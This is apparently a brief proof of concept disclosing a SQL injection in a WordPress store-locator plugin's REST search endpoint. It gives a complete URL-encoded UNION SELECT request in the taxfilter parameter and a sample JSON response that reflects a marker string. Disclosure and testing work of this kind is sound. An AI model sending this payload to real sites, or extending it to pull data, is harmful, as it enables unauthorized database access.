# Redacted proof of concept

The request uses a fixed marker. The number of selected expressions must match the result columns on the test installation.

```http
GET /?rest_route=/simplelocator/v2/search/&allow_empty_address=true&taxfilter%5Bcat%5D%5B0%5D=0%29%20UNION%20SELECT%20%27SL_SQLI_PROBE%27%2C2%2C3%2C4%2C5%2C6%2C7%2C8%2C9%2C10%2C11%2C12%20FROM%20%28SELECT%20%27location%27%20AS%20post_type%2C%27publish%27%20AS%20post_status%29%20AS%20t%20--%20 HTTP/1.1
Host: example.invalid
Accept: application/json
Connection: close
```

The documented response returned HTTP 200 and reflected the injected expression in `results[0].title`, showing that `taxfilter` changed the SQL result. A marker-based check yields a response such as:

```json
{"status":"success","results":[{"title":"SL_SQLI_PROBE"}]}
```

